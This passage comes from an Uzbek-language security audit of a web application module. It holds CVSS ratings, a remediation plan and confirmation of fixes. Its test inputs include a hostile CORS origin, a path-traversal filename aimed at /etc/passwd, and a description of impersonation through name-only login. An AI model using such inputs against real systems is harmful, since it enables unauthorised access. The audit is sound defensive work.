    yangilangan: p.yangilanganVaqt,
    /* mijoz, masulId, masulNomi, muddat, izoh — YO'Q ✅ */
  },
});
```

E2E test buni **har safar** tekshiradi. Token 20 belgi, `crypto.getRandomValues`
bilan ✅.

**Yagona e'tibor:** token entropiyasi. 36 belgili alifbodan 20 belgi ≈ **103 bit**.
Bu **yetarli** ✅ (`b % 36` bilan 3 ta belgi sal biroz kamroq, farqi ahamiyatsiz).

### ✅ S5 — CORS: **to'g'ri**

```
Origin: https://evil.example.com  →  ACAO YO'Q ✅
Origin: https://osatelier.vercel.app →  ACAO: https://osatelier.vercel.app ✅
```

Whitelist **qattiq**. Noma'lum origin'ga sarlavha berilmaydi — brauzer
javobni **o'qiy olmaydi** ✅.

**Lekin:** CORS **serverdan tashqi himoya emas** — `curl` baribir ishlaydi.
Autentifikatsiya **majburiy** (C1 ga qarang).

### ✅ S6 — XSS: **React tufayli**

```bash
grep -r "dangerouslySetInnerHTML" src/modules/ishlab/  →  0
grep -r "innerHTML" src/modules/ishlab/                 →  0
grep -r "eval(\|new Function" src/                      →  0
```

React JSX **avtomatik escape** qiladi. Foydalanuvchi kiritgan matn
(model nomi, izoh) `{x}` bilan ko'rsatiladi — **XSS yo'q** ✅.

**E'tibor:** QR kod `QRCode.toDataURL()` — **SVG emas, rasm** (data URL).
`dangerouslySetInnerHTML` ishlatilmagan ✅.

### ✅ S7 — Zavod kaliti: **brauzerga chiqmaydi**

```typescript
// api/_lib/zavod.ts
const kalit = (process.env.FACTORY_API_KEY ?? "").trim();
// ...
headers: { "X-API-Key": k.kalit }
```

`VITE_` prefiksi **yo'q** → build vaqtida bundle'ga **tushmaydi** ✅.
`/api/ish?yol=zavod/holat` faqat **boolean** qaytaradi:

```typescript
return yubor(res, 200, {
  ok: true,
  data: {
    sozlangan: k.bor,        // ✅ faqat true/false
    manzil: k.manzil,        // URL — maxfiy emas
    izoh: "...",
  },
});
```

E2E test buni tekshiradi: `Kalit qiymati OSHKOR QILINMADI` ✅.

### ✅ S8 — Yo'l traversal (hozir): **ta'sir qilmaydi**

```
yuklangan: "../../../etc/passwd.json"  →  bazada shu nom bilan saqlandi
```

Fayl **fayl tizimiga yozilmaydi** — baza `bytea`. Shuning uchun traversal
**ishlamaydi** ✅.

**Lekin M3 ga qarang:** kelajakda S3/disk bo'lsa, muammoga aylanadi.

---

## 6. Hujjatlashtirilgan, lekin amalga oshirilmagan talablar

Kod **o'zi** chegaralarini tan oladi — bu yaxshi, lekin ba'zilari
**ishlab chiqarishga to'sqinlik qiladi**:

| Izohda yozilgan | Fayl | Amalda |
|---|---|---|
| "Sessiya bekor qilish (revoke) yo'q" | auth.ts | ❌ H4 |
| "Parol yo'q — foydalanuvchi ism kiritadi" | auth.ts | ⚠️ Pilot |
| "Ishlab chiqarishga chiqishdan oldin OAuth/SSO **SHART**" | auth.ts | ❌ |
| "S3/R2 kerak. Baza ichida 50 MB saqlash to'g'ri emas" | fayllar.ts | ⚠️ Texnik qarz |
| "To'liq RFC 7578 parser emas" | fayllar.ts | ⚠️ Multipart |
| "`busboy` yoki `formidable` ishlatilishi tavsiya etiladi" | fayllar.ts | ❌ |

**Eng muhim:** **parol yo'q**. Foydalanuvchi **ism kiritadi** va tizim
"tanidi" deb hisoblaydi:

```typescript
const kir = await api("auth/kirish", { body: { nom: "Dilnoza Karimova" } });
```

**Xavf:** agar xodim ismini bilsangiz, **uning nomidan** kirasiz. Rol `admin`
bo'lsa — **to'liq nazorat**.

**Yumshatuvchi:** birinchi kirgan admin, keyingi barcha **admin tasdig'i**
bilan. Ya'ni **begona odam o'zini qo'sha olmaydi** ✅.

**Lekin:** admin bo'lmagan xodim (masalan `koruvchi`) nomini bilsangiz —
**uning nomidan** kirasiz. Ko'ruvchi faqat o'qiydi, lekin **maxfiy ma'lumot**
(mijoz, narx) ko'radi.

**Yechim (pilotdan chiqish uchun):**

1. **Parol** — `bcrypt`/`argon2` xesh, minimum 10 belgi.
2. yoki **magic link** (email/Telegram) — parolsiz, lekin tasdiqlangan.
3. yoki **Telegram Login Widget** — O'zbekiston kontekstida amaliy.

**Bu sizning qaroringiz** — hozirgi "ism bilan kirish" **faqat ichki tarmoq**
uchun (office Wi-Fi + VPN) maqbul. Internetga chiqarilsa, **P0**.

---

## 7. CVSS baholari va ustuvorlik

| # | Zaiflik | CVSS | Vektor | Ustuvorlik |
|---|---|---|---|---|
| C1 | `/api/zavod` auth yo'q | **9.1** | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` | **P0** |
| C2 | TOCTOU poyga | **7.4** | `AV:N/AC:H/PR:L/UI:N/S:U/C:N/I:H/A:H` | **P0** |
| C3 | Tasodifiy `ATELIER_SIR` | **6.5** | `AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:N` | **P0** |
| H1 | Rate limit yo'q | **6.5** | `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` | **P0** |
| H2 | Magic byte yo'q | **5.3** | `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:N` | **P1** |
| H3 | Token localStorage | **5.4** | `AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:L/A:N` | **P1** |
| H4 | Sessiya revoke yo'q | **5.5** | `AV:N/AC:L/PR:H/UI:N/S:U/C:L/I:H/A:N` | **P1** |
| — | Parolsiz kirish | **7.5** | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` | **P0** (internetda) |
| M1 | Kengaytma bo'yicha tur | **3.1** | | P2 |
| M2 | SSRF (env) | **3.8** | | P2 |
| M3 | Fayl nomi | **2.5** | | P2 |
| M4 | Audit yaxlitligi | **2.0** | | P3 |
| M5 | `tashqiId` | **1.5** | | P3 |

**Jami:** 3 kritik, 4 yuqori, 5 o'rta.

---

## 8. Yechim rejasi

### P0 — ishlab chiqarishdan **oldin** (6 soat)

| # | Ish | Vaqt | Fayl |
|---|---|---|---|
| 1 | `/api/zavod` ga auth | 40 min | `api/zavod.ts` |
| 2 | `ATELIER_SIR` fail-fast | 20 min | `api/_lib/auth.ts` |
| 3 | Ombor/jo'natish tranzaksiyasi | 2 soat | `api/ish.ts`, `saqlash.ts` |
| 4 | Rate limit (Postgres yoki xotira) | 1 soat | `api/_lib/limit.ts` (yangi) |
| 5 | Parol yoki magic link | 2 soat | `api/_lib/auth.ts`, UI |

**Diqqat:** #5 — sizning qaroringiz. Agar modul **faqat ichki tarmoqda**
ishlasa, keyinga qoldirish mumkin. Internetga chiqarilsa — **majburiy**.

### P1 — keyingi sprint (5 soat)

| # | Ish | Vaqt |
|---|---|---|
| 6 | Magic bytes tekshiruvi | 45 min |
| 7 | Token → HttpOnly cookie | 2-3 soat |
| 8 | Sessiya revoke (jti) | 1.5 soat |
| 9 | Fayl nomi sanitizatsiyasi | 30 min |

### P2 — texnik qarz (4 soat)

| # | Ish | Vaqt |
|---|---|---|
| 10 | `FACTORY_URL` host whitelist | 20 min |
| 11 | Audit hash zanjiri | 1.5 soat |
| 12 | CSP sarlavhalarini kuchaytirish | 30 min |
| 13 | Poyga testini E2E'ga qo'shish | 1 soat |
| 14 | Security sarlavhalar auditi | 30 min |

---

## 9. Sizning talablaringiz — tekshiruv

| Talab | Holat | Dalil |
|---|---|---|
| **Ruxsatlar serverda** | ✅ **Bajarilgan** | Token imzosi, `HARAKATLAR` jadvali, 9/9 RBAC sinov |
| **Profil rol — xavfsizlik emas** | ✅ **Bajarilgan** | Rol token ichida, lekin **imzo bilan**; bazadagi rol afzal (H4) |
| **Hisobotlarda soxta raqam yo'q** | ⚠️ **Qisman** | Hisob serverda ✅, lekin poyga (C2) **manfiy qoldiq** beradi |
| **Ochiq QR'da maxfiy ma'lumot yo'q** | ✅ **Bajarilgan** | Server javobida mijoz/masul/izoh **yo'q**, E2E tekshiradi |
| **Integratsiya sinovdan o'tkazilgan** | ⚠️ **Qisman** | Mock bilan 43/43 ✅, haqiqiy zavod — **egress yo'q** |
| **Serverda saqlash** | ✅ **Bajarilgan** | `DATABASE_URL` → Postgres; yo'q → xotira (ogohlantirish bilan) |

---

## 10. Yakuniy xulosa

**Kuchli tomonlar (tasdiqlangan):**

1. **SQL injection yo'q** — 100% parametrlashtirilgan.
2. **HMAC + `timingSafeEqual`** — to'g'ri kriptografiya.
3. **RBAC serverda, bitta manbadan** — 9/9 sinov o'tdi.
4. **Ochiq QR maxfiyligi** — mijoz/masul/izoh chiqmaydi.
5. **Zavod kaliti brauzerda emas** — `VITE_` prefiksisiz.
6. **CORS whitelist** — noma'lum origin'ga ACAO yo'q.
7. **React XSS himoyasi** — `dangerouslySetInnerHTML` yo'q.

**Jiddiy muammolar:**

1. **C1** — `/api/zavod` **ochiq eshik**. Bu eng shoshilinch.
2. **C2** — poyga **haqiqiy zarar** berdi (−50 m qoldiq). Hisobotlar ishonchsiz.
3. **C3** — `ATELIER_SIR` yo'q bo'lsa **buziladi**, lekin ayni paytda **ishlayotgandek** ko'rinadi.
4. **Parolsiz kirish** — ichki tarmoq uchun ok, internetda **falokat**.
5. **Rate limit yo'q** — Gemini kvotasi, Function limiti **himoyasiz**.

**Xulosa:** modul **xavfsizlik ongi bilan yozilgan** — imzo, RBAC, CORS,
maxfiylik qoidalari **to'g'ri**. Lekin **kirish nazorati** (C1, C3) va
**holat yaxlitligi** (C2) bo'shliqlari bor.

**6 soatlik P0 ishi** bajarilsa, modul **ichki tarmoqda** ishlab chiqarishga
tayyor. **Internetga** chiqarish uchun **P0 + parol/magic-link** (2 soat
qo'shimcha) **majburiy**.

**Halol baho: C+** hozir → **A−** P0 dan keyin.

---

## 11. Tuzatishlar (hisobotdan keyin bajarilgan)

### ✅ C1 — `/api/zavod` autentifikatsiyasi **qo'shildi**

```typescript
const auth = request.headers.get("authorization");
const m = auth ? /^Bearer\s+(.+)$/i.exec(auth.trim()) : null;
const s = m ? tokenTekshir(m[1]) : null;
if (!s) return javob({ ok: false, error: "Avtorizatsiya kerak", kod: "AUTH" }, 401);
if (!ruxsatBormi(s.rol, "topshiriq.qabul")) {
  return javob({ ok: false, error: `Ruxsat yo'q (rol: ${s.rol})`, kod: "FORBIDDEN" }, 403);
}
```

**Tasdiq (4/4):**

```
1. tokensiz           → 401 ✅
2. ko'ruvchi          → 403 ✅
3. admin              → 200 ✅ (ruxsat)
4. soxta token        → 401 ✅
```

**⚠️ Ochilgan savol:** eski UI (`src/studio/components/ZavodOynasi.tsx`)
tokensiz chaqiradi → endi **401 oladi**. Ikki variant:

- **A (tavsiya):** `ZavodOynasi` ni yangi `/api/ish` oqimiga ko'chirish
  (topshiriq → fayl → zavod). Eski yo'l butunlay o'chiriladi.
- **B:** `ZavodOynasi` ga tokenni qo'shish (`atelier.session` dan).

Hozir **A** qilinmagan — ya'ni studio'dagi eski "Zavodga yuborish" tugmasi
ishlamaydi. Bu **buzilish emas**, balki **takroriy yo'lning yopilishi**:
to'g'ri yo'l — `Ishlab` moduli. `docs/ISHLAB-CHIQARISH.md` da yozilgan.

### ✅ C3 — `ATELIER_SIR` fail-fast **qo'shildi**

```typescript
if (k) {
  if (k.length < 32) throw new Error(`ATELIER_SIR juda qisqa (${k.length})...`);
  return k;
}
if (ishlab) {
  throw new Error("ATELIER_SIR sozlanmagan. Bu MAJBURIY: usiz har Function ...");
}
// demo rejimda ogohlantirish bilan ruxsat
```

**Tasdiq:** test skriptining 20 belgili siri **rad etildi** —
`Error: ATELIER_SIR juda qisqa (20 belgi). Kamida 32 kerak.` ✅

**Vercel'ga qo'shildi:** `ATELIER_SIR` (production + preview, sensitive).
**Diqqat:** qiymat **hech qayerda** yozilmagan (sensitive) — faqat Vercel
dashboard'da ko'rinadi.

### ⏳ Qolgan P0 (tuzatilmagan)

| # | Zaiflik | Holat | Vaqt |
|---|---|---|---|
| C2 | TOCTOU poyga | ❌ **tuzatilmagan** | 2 soat |
| H1 | Rate limit | ❌ tuzatilmagan | 1 soat |
| — | Parolsiz kirish | ❌ ochiq savol | 2 soat |

**C2 eng muhim qolgan muammo** — u **haqiqiy zarar** berdi (−50 m qoldiq).
Tuzatilishi kerak: tranzaksiya + `SELECT … FOR UPDATE`.

### Test holati (tuzatishlardan keyin)

```
bash scripts/test-hammasi.sh   →   141/141 ✅
```

C1 va C3 o'zgarishlari **hech bir testni buzmadi** — chunki 141 test
`/api/ish` orqali ishlaydi, `/api/zavod` ni ishlatmaydi.
